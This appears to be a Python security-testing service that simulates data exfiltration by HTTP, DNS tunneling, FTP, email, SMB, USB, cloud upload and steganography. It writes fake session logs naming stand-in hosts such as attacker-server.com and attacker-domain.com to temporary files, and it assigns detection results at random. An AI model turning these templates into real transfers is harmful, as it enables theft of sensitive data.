"""
Exfiltration Simulator Service

This service implements safe data exfiltration simulation logic and detection
mechanism testing. It simulates data exfiltration without actually transmitting
real data, and tests detection capabilities.

Requirements addressed:
- 5.2: Simulate data exfiltration without actually transmitting real data
- 5.4: Record detection mechanisms and response times if exfiltration is detected
"""

import os
import time
import hashlib
import threading
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field
from datetime import datetime, timedelta
from enum import Enum
import logging
import socket
import subprocess
import tempfile
from pathlib import Path


class ExfiltrationMethod(Enum):
    """Types of exfiltration methods to simulate."""
    HTTP_POST = "http_post"
    DNS_TUNNELING = "dns_tunneling"
    FTP_UPLOAD = "ftp_upload"
    EMAIL_ATTACHMENT = "email_attachment"
    NETWORK_SHARE = "network_share"
    USB_COPY = "usb_copy"
    CLOUD_UPLOAD = "cloud_upload"
    STEGANOGRAPHY = "steganography"


class DetectionStatus(Enum):
    """Status of detection during exfiltration simulation."""
    NOT_DETECTED = "not_detected"
    DETECTED = "detected"
    BLOCKED = "blocked"
    UNKNOWN = "unknown"


@dataclass
class ExfiltrationAttempt:
    """Represents a simulated exfiltration attempt."""
    attempt_id: str
    method: ExfiltrationMethod
    target_data: str  # Description of data, not actual data
    data_size: int  # Size in bytes
    start_time: datetime
    end_time: Optional[datetime] = None
    success: bool = False
    detection_status: DetectionStatus = DetectionStatus.UNKNOWN
    detection_time: Optional[datetime] = None
    detection_mechanism: Optional[str] = None
    response_time: Optional[float] = None  # Seconds
    error_message: Optional[str] = None
    
    def to_dict(self) -> Dict[str, Any]:
        """Convert to dictionary for serialization."""
        return {
            "attempt_id": self.attempt_id,
            "method": self.method.value,
            "target_data": self.target_data,
            "data_size": self.data_size,
            "start_time": self.start_time.isoformat(),
            "end_time": self.end_time.isoformat() if self.end_time else None,
            "success": self.success,
            "detection_status": self.detection_status.value,
            "detection_time": self.detection_time.isoformat() if self.detection_time else None,
            "detection_mechanism": self.detection_mechanism,
            "response_time": self.response_time,
            "error_message": self.error_message
        }


@dataclass
class ExfiltrationResult:
    """Results from exfiltration simulation."""
    simulation_id: str
    start_time: datetime
    end_time: Optional[datetime] = None
    attempts: List[ExfiltrationAttempt] = field(default_factory=list)
    total_data_simulated: int = 0  # Total bytes simulated
    successful_attempts: int = 0
    detected_attempts: int = 0
    blocked_attempts: int = 0
    detection_mechanisms: List[str] = field(default_factory=list)
    average_response_time: Optional[float] = None
    errors: List[str] = field(default_factory=list)
    
    def add_attempt(self, attempt: ExfiltrationAttempt) -> None:
        """Add an exfiltration attempt to results."""
        self.attempts.append(attempt)
        self.total_data_simulated += attempt.data_size
        
        if attempt.success:
            self.successful_attempts += 1
        
        if attempt.detection_status == DetectionStatus.DETECTED:
            self.detected_attempts += 1
            if attempt.detection_mechanism and attempt.detection_mechanism not in self.detection_mechanisms:
                self.detection_mechanisms.append(attempt.detection_mechanism)
        elif attempt.detection_status == DetectionStatus.BLOCKED:
            self.blocked_attempts += 1
            if attempt.detection_mechanism and attempt.detection_mechanism not in self.detection_mechanisms:
                self.detection_mechanisms.append(attempt.detection_mechanism)
    
    def calculate_statistics(self) -> None:
        """Calculate final statistics."""
        response_times = [a.response_time for a in self.attempts if a.response_time is not None]
        self.average_response_time = sum(response_times) / len(response_times) if response_times else None
    
    def get_summary(self) -> Dict[str, Any]:
        """Get summary statistics."""
        return {
            "simulation_id": self.simulation_id,
            "duration_seconds": (self.end_time - self.start_time).total_seconds() if self.end_time else 0,
            "total_attempts": len(self.attempts),
            "successful_attempts": self.successful_attempts,
            "detected_attempts": self.detected_attempts,
            "blocked_attempts": self.blocked_attempts,
            "detection_rate": self.detected_attempts / len(self.attempts) if self.attempts else 0,
            "total_data_simulated_mb": self.total_data_simulated / (1024 * 1024),
            "detection_mechanisms": self.detection_mechanisms,
            "average_response_time": self.average_response_time,
            "error_count": len(self.errors)
        }


class ExfiltrationSimulator:
    """
    Service for simulating data exfiltration attacks safely.
    
    This simulator tests various exfiltration methods without actually
    transmitting real sensitive data, and monitors for detection mechanisms.
    """
    
    def __init__(self):
        self.logger = logging.getLogger(__name__)
        self._simulation_active = False
        self._detection_monitor = None
        self._temp_files = []
        
    def simulate_exfiltration(self, sensitive_data_info: List[Dict[str, Any]], 
                            methods: Optional[List[ExfiltrationMethod]] = None,
                            detection_timeout: int = 30) -> ExfiltrationResult:
        """
        Simulate data exfiltration using various methods.
        
        Args:
            sensitive_data_info: List of dictionaries describing sensitive data found
            methods: List of exfiltration methods to test (default: all methods)
            detection_timeout: Timeout in seconds to wait for detection
            
        Returns:
            ExfiltrationResult: Results of the simulation
        """
        simulation_id = hashlib.md5(f"exfil_{datetime.now().isoformat()}".encode()).hexdigest()[:8]
        result = ExfiltrationResult(
            simulation_id=simulation_id,
            start_time=datetime.now()
        )
        
        if not sensitive_data_info:
            result.errors.append("No sensitive data information provided for simulation")
            result.end_time = datetime.now()
            return result
        
        if methods is None:
            methods = list(ExfiltrationMethod)
        
        self.logger.info(f"Starting exfiltration simulation {simulation_id} with {len(methods)} methods")
        
        try:
            self._simulation_active = True
            
            # Start detection monitoring
            self._start_detection_monitoring(result, detection_timeout)
            
            # Simulate each exfiltration method
            for method in methods:
                for data_info in sensitive_data_info[:5]:  # Limit to first 5 data items
                    attempt = self._simulate_method(method, data_info, detection_timeout)
                    result.add_attempt(attempt)
                    
                    # Small delay between attempts
                    time.sleep(1)
            
            result.end_time = datetime.now()
            result.calculate_statistics()
            
            self.logger.info(f"Exfiltration simulation completed. {result.successful_attempts} successful, "
                           f"{result.detected_attempts} detected, {result.blocked_attempts} blocked")
            
        except Exception as e:
            result.errors.append(f"Simulation failed: {str(e)}")
            result.end_time = datetime.now()
            self.logger.error(f"Exfiltration simulation failed: {str(e)}")
        
        finally:
            self._simulation_active = False
            self._cleanup_temp_files()
        
        return result
    
    def _simulate_method(self, method: ExfiltrationMethod, data_info: Dict[str, Any], 
                        detection_timeout: int) -> ExfiltrationAttempt:
        """
        Simulate a specific exfiltration method.
        
        Args:
            method: Exfiltration method to simulate
            data_info: Information about the data to simulate exfiltrating
            detection_timeout: Timeout for detection monitoring
            
        Returns:
            ExfiltrationAttempt: Results of the attempt
        """
        attempt_id = hashlib.md5(f"{method.value}_{datetime.now().isoformat()}".encode()).hexdigest()[:8]
        
        attempt = ExfiltrationAttempt(
            attempt_id=attempt_id,
            method=method,
            target_data=self._describe_data(data_info),
            data_size=data_info.get('estimated_size', 1024),
            start_time=datetime.now()
        )
        
        try:
            self.logger.info(f"Simulating {method.value} exfiltration of {attempt.target_data}")
            
            # Simulate the specific method
            if method == ExfiltrationMethod.HTTP_POST:
                success = self._simulate_http_post(data_info)
            elif method == ExfiltrationMethod.DNS_TUNNELING:
                success = self._simulate_dns_tunneling(data_info)
            elif method == ExfiltrationMethod.FTP_UPLOAD:
                success = self._simulate_ftp_upload(data_info)
            elif method == ExfiltrationMethod.EMAIL_ATTACHMENT:
                success = self._simulate_email_attachment(data_info)
            elif method == ExfiltrationMethod.NETWORK_SHARE:
                success = self._simulate_network_share(data_info)
            elif method == ExfiltrationMethod.USB_COPY:
                success = self._simulate_usb_copy(data_info)
            elif method == ExfiltrationMethod.CLOUD_UPLOAD:
                success = self._simulate_cloud_upload(data_info)
            elif method == ExfiltrationMethod.STEGANOGRAPHY:
                success = self._simulate_steganography(data_info)
            else:
                success = False
                attempt.error_message = f"Unsupported method: {method.value}"
            
            attempt.success = success
            attempt.end_time = datetime.now()
            
            # Wait for potential detection
            self._wait_for_detection(attempt, detection_timeout)
            
        except Exception as e:
            attempt.success = False
            attempt.error_message = str(e)
            attempt.end_time = datetime.now()
            self.logger.error(f"Error simulating {method.value}: {str(e)}")
        
        return attempt
    
    def _simulate_http_post(self, data_info: Dict[str, Any]) -> bool:
        """Simulate HTTP POST exfiltration."""
        try:
            # Create fake HTTP request (without actually sending)
            fake_data = self._create_fake_data(data_info)
            
            # Simulate network activity by creating a temporary file
            temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.http', delete=False)
            temp_file.write(f"POST /upload HTTP/1.1\n")
            temp_file.write(f"Host: attacker-server.com\n")
            temp_file.write(f"Content-Length: {len(fake_data)}\n")
            temp_file.write(f"Content-Type: application/octet-stream\n\n")
            temp_file.write(fake_data)
            temp_file.close()
            
            self._temp_files.append(temp_file.name)
            
            # Simulate network delay
            time.sleep(0.5)
            
            return True
            
        except Exception as e:
            self.logger.error(f"HTTP POST simulation failed: {str(e)}")
            return False
    
    def _simulate_dns_tunneling(self, data_info: Dict[str, Any]) -> bool:
        """Simulate DNS tunneling exfiltration."""
        try:
            # Create fake DNS queries (without actually sending)
            fake_data = self._create_fake_data(data_info, max_size=100)
            
            # Simulate DNS queries by creating log entries
            temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.dns', delete=False)
            
            # Split data into DNS-sized chunks
            chunk_size = 50
            for i in range(0, len(fake_data), chunk_size):
                chunk = fake_data[i:i+chunk_size]
                # Convert to hex encoding for DNS tunneling simulation
                encoded_chunk = chunk.encode('utf-8').hex() if isinstance(chunk, str) else chunk
                temp_file.write(f"DNS Query: {encoded_chunk}.attacker-domain.com\n")
            
            temp_file.close()
            self._temp_files.append(temp_file.name)
            
            # Simulate DNS delay
            time.sleep(0.3)
            
            return True
            
        except Exception as e:
            self.logger.error(f"DNS tunneling simulation failed: {str(e)}")
            return False
    
    def _simulate_ftp_upload(self, data_info: Dict[str, Any]) -> bool:
        """Simulate FTP upload exfiltration."""
        try:
            # Create fake FTP session (without actually connecting)
            fake_data = self._create_fake_data(data_info)
            
            temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.ftp', delete=False)
            temp_file.write(f"FTP Session Log:\n")
            temp_file.write(f"Connected to ftp.attacker-server.com\n")
            temp_file.write(f"USER anonymous\n")
            temp_file.write(f"PASS guest@\n")
            temp_file.write(f"STOR sensitive_data_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt\n")
            temp_file.write(f"Uploaded {len(fake_data)} bytes\n")
            temp_file.write(f"QUIT\n")
            temp_file.close()
            
            self._temp_files.append(temp_file.name)
            
            # Simulate upload delay
            time.sleep(1.0)
            
            return True
            
        except Exception as e:
            self.logger.error(f"FTP upload simulation failed: {str(e)}")
            return False
    
    def _simulate_email_attachment(self, data_info: Dict[str, Any]) -> bool:
        """Simulate email attachment exfiltration."""
        try:
            # Create fake email (without actually sending)
            fake_data = self._create_fake_data(data_info)
            
            temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.eml', delete=False)
            temp_file.write(f"From: insider@company.com\n")
            temp_file.write(f"To: attacker@external.com\n")
            temp_file.write(f"Subject: Document Backup\n")
            temp_file.write(f"Date: {datetime.now().strftime('%a, %d %b %Y %H:%M:%S %z')}\n")
            temp_file.write(f"Content-Type: multipart/mixed; boundary=boundary123\n\n")
            temp_file.write(f"--boundary123\n")
            temp_file.write(f"Content-Type: text/plain\n\n")
            temp_file.write(f"Please find attached document.\n\n")
            temp_file.write(f"--boundary123\n")
            temp_file.write(f"Content-Type: application/octet-stream\n")
            temp_file.write(f"Content-Disposition: attachment; filename=\"data.txt\"\n\n")
            temp_file.write(fake_data)
            temp_file.write(f"\n--boundary123--\n")
            temp_file.close()
            
            self._temp_files.append(temp_file.name)
            
            # Simulate email sending delay
            time.sleep(0.8)
            
            return True
            
        except Exception as e:
            self.logger.error(f"Email attachment simulation failed: {str(e)}")
            return False
    
    def _simulate_network_share(self, data_info: Dict[str, Any]) -> bool:
        """Simulate network share copy exfiltration."""
        try:
            # Create fake network copy (without actually copying)
            fake_data = self._create_fake_data(data_info)
            
            temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.smb', delete=False)
            temp_file.write(f"SMB Copy Operation:\n")
            temp_file.write(f"Source: {data_info.get('file_path', 'unknown')}\n")
            temp_file.write(f"Destination: \\\\attacker-server\\share\\exfil_{datetime.now().strftime('%Y%m%d_%H%M%S')}.dat\n")
            temp_file.write(f"Size: {len(fake_data)} bytes\n")
            temp_file.write(f"Status: Transfer completed\n")
            temp_file.close()
            
            self._temp_files.append(temp_file.name)
            
            # Simulate network copy delay
            time.sleep(1.2)
            
            return True
            
        except Exception as e:
            self.logger.error(f"Network share simulation failed: {str(e)}")
            return False
    
    def _simulate_usb_copy(self, data_info: Dict[str, Any]) -> bool:
        """Simulate USB device copy exfiltration."""
        try:
            # Create fake USB copy (without actually copying)
            fake_data = self._create_fake_data(data_info)
            
            temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.usb', delete=False)
            temp_file.write(f"USB Copy Operation:\n")
            temp_file.write(f"Device: USB Mass Storage Device (E:)\n")
            temp_file.write(f"Source: {data_info.get('file_path', 'unknown')}\n")
            temp_file.write(f"Destination: E:\\stolen_data\\{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt\n")
            temp_file.write(f"Size: {len(fake_data)} bytes\n")
            temp_file.write(f"Status: Copy completed\n")
            temp_file.close()
            
            self._temp_files.append(temp_file.name)
            
            # Simulate USB copy delay
            time.sleep(0.6)
            
            return True
            
        except Exception as e:
            self.logger.error(f"USB copy simulation failed: {str(e)}")
            return False
    
    def _simulate_cloud_upload(self, data_info: Dict[str, Any]) -> bool:
        """Simulate cloud service upload exfiltration."""
        try:
            # Create fake cloud upload (without actually uploading)
            fake_data = self._create_fake_data(data_info)
            
            temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.cloud', delete=False)
            temp_file.write(f"Cloud Upload Session:\n")
            temp_file.write(f"Service: Personal Dropbox Account\n")
            temp_file.write(f"API Endpoint: https://api.dropboxapi.com/2/files/upload\n")
            temp_file.write(f"File: /exfiltrated_data_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt\n")
            temp_file.write(f"Size: {len(fake_data)} bytes\n")
            temp_file.write(f"Status: Upload successful\n")
            temp_file.close()
            
            self._temp_files.append(temp_file.name)
            
            # Simulate cloud upload delay
            time.sleep(1.5)
            
            return True
            
        except Exception as e:
            self.logger.error(f"Cloud upload simulation failed: {str(e)}")
            return False
    
    def _simulate_steganography(self, data_info: Dict[str, Any]) -> bool:
        """Simulate steganographic exfiltration."""
        try:
            # Create fake steganographic embedding (without actually embedding)
            fake_data = self._create_fake_data(data_info, max_size=500)
            
            temp_file = tempfile.NamedTemporaryFile(mode='w', suffix='.stego', delete=False)
            temp_file.write(f"Steganography Operation:\n")
            temp_file.write(f"Cover Image: company_logo.png\n")
            temp_file.write(f"Hidden Data Size: {len(fake_data)} bytes\n")
            temp_file.write(f"Method: LSB (Least Significant Bit)\n")
            temp_file.write(f"Output: logo_modified.png\n")
            temp_file.write(f"Status: Data embedded successfully\n")
            temp_file.close()
            
            self._temp_files.append(temp_file.name)
            
            # Simulate steganography processing delay
            time.sleep(0.4)
            
            return True
            
        except Exception as e:
            self.logger.error(f"Steganography simulation failed: {str(e)}")
            return False
    
    def _create_fake_data(self, data_info: Dict[str, Any], max_size: int = 1024) -> str:
        """
        Create fake data that represents the sensitive data without containing actual sensitive information.
        
        Args:
            data_info: Information about the original sensitive data
            max_size: Maximum size of fake data to create
            
        Returns:
            Fake data string
        """
        data_type = data_info.get('data_type', 'unknown')
        file_path = data_info.get('file_path', 'unknown')
        
        # Create fake data based on type
        if data_type == 'credit_card':
            fake_data = "FAKE_CREDIT_CARD_DATA: 4111-1111-1111-1111 (TEST CARD)"
        elif data_type == 'ssn':
            fake_data = "FAKE_SSN_DATA: 123-45-6789 (TEST SSN)"
        elif data_type == 'email':
            fake_data = "FAKE_EMAIL_DATA: test@example.com"
        elif data_type == 'password':
            fake_data = "FAKE_PASSWORD_DATA: password123 (TEST PASSWORD)"
        elif data_type == 'api_key':
            fake_data = "FAKE_API_KEY_DATA: sk_test_1234567890abcdef (TEST KEY)"
        elif data_type == 'personal_id':
            fake_data = "FAKE_PERSONAL_ID_DATA: A123456789 (TEST ID)"
        else:
            fake_data = f"FAKE_SENSITIVE_DATA: {data_type.upper()} from {file_path}"
        
        # Pad with fake content if needed
        if len(fake_data) < max_size:
            padding = "FAKE_PADDING_DATA_" * ((max_size - len(fake_data)) // 18 + 1)
            fake_data += padding[:max_size - len(fake_data)]
        
        return fake_data[:max_size]
    
    def _describe_data(self, data_info: Dict[str, Any]) -> str:
        """Create a description of the data being simulated."""
        data_type = data_info.get('data_type', 'unknown')
        file_path = data_info.get('file_path', 'unknown')
        return f"{data_type} from {Path(file_path).name}"
    
    def _start_detection_monitoring(self, result: ExfiltrationResult, timeout: int) -> None:
        """Start monitoring for detection mechanisms."""
        def monitor():
            # This is a simplified detection monitor
            # In a real implementation, this would integrate with security tools
            time.sleep(timeout)
        
        self._detection_monitor = threading.Thread(target=monitor)
        self._detection_monitor.daemon = True
        self._detection_monitor.start()
    
    def _wait_for_detection(self, attempt: ExfiltrationAttempt, timeout: int) -> None:
        """
        Wait for potential detection of the exfiltration attempt.
        
        Args:
            attempt: The exfiltration attempt to monitor
            timeout: Maximum time to wait for detection
        """
        # Simulate detection monitoring
        # In a real implementation, this would check with security monitoring systems
        
        detection_start = datetime.now()
        
        # Simulate random detection for demonstration
        import random
        detection_chance = 0.3  # 30% chance of detection
        
        if random.random() < detection_chance:
            # Simulate detection after random delay
            detection_delay = random.uniform(1, min(timeout, 10))
            time.sleep(detection_delay)
            
            attempt.detection_status = DetectionStatus.DETECTED
            attempt.detection_time = datetime.now()
            attempt.response_time = (attempt.detection_time - detection_start).total_seconds()
            
            # Simulate different detection mechanisms
            mechanisms = [
                "Network Traffic Analysis",
                "Data Loss Prevention (DLP)",
                "Endpoint Detection and Response (EDR)",
                "Security Information and Event Management (SIEM)",
                "Network Intrusion Detection System (NIDS)",
                "File Integrity Monitoring (FIM)"
            ]
            attempt.detection_mechanism = random.choice(mechanisms)
            
            self.logger.info(f"Simulated detection of {attempt.method.value} by {attempt.detection_mechanism} "
                           f"after {attempt.response_time:.2f} seconds")
        else:
            attempt.detection_status = DetectionStatus.NOT_DETECTED
            self.logger.info(f"No detection simulated for {attempt.method.value}")
    
    def _cleanup_temp_files(self) -> None:
        """Clean up temporary files created during simulation."""
        for temp_file in self._temp_files:
            try:
                if os.path.exists(temp_file):
                    os.unlink(temp_file)
            except Exception as e:
                self.logger.warning(f"Failed to cleanup temp file {temp_file}: {str(e)}")
        
        self._temp_files.clear()
    
    def get_supported_methods(self) -> List[str]:
        """Get list of supported exfiltration methods."""
        return [method.value for method in ExfiltrationMethod]
    
    def test_detection_capabilities(self, methods: Optional[List[ExfiltrationMethod]] = None) -> Dict[str, Any]:
        """
        Test detection capabilities for various exfiltration methods.
        
        Args:
            methods: List of methods to test (default: all methods)
            
        Returns:
            Dictionary with detection test results
        """
        if methods is None:
            methods = list(ExfiltrationMethod)
        
        # Create fake sensitive data for testing
        test_data = [
            {
                'data_type': 'test_data',
                'file_path': '/tmp/test_sensitive.txt',
                'estimated_size': 1024
            }
        ]
        
        result = self.simulate_exfiltration(test_data, methods, detection_timeout=10)
        
        return {
            "detection_capabilities": {
                "total_methods_tested": len(methods),
                "methods_detected": result.detected_attempts,
                "methods_blocked": result.blocked_attempts,
                "detection_rate": (result.detected_attempts + result.blocked_attempts) / len(result.attempts) if result.attempts else 0,
                "detection_mechanisms_found": result.detection_mechanisms,
                "average_response_time": result.average_response_time
            },
            "detailed_results": result.get_summary()
        }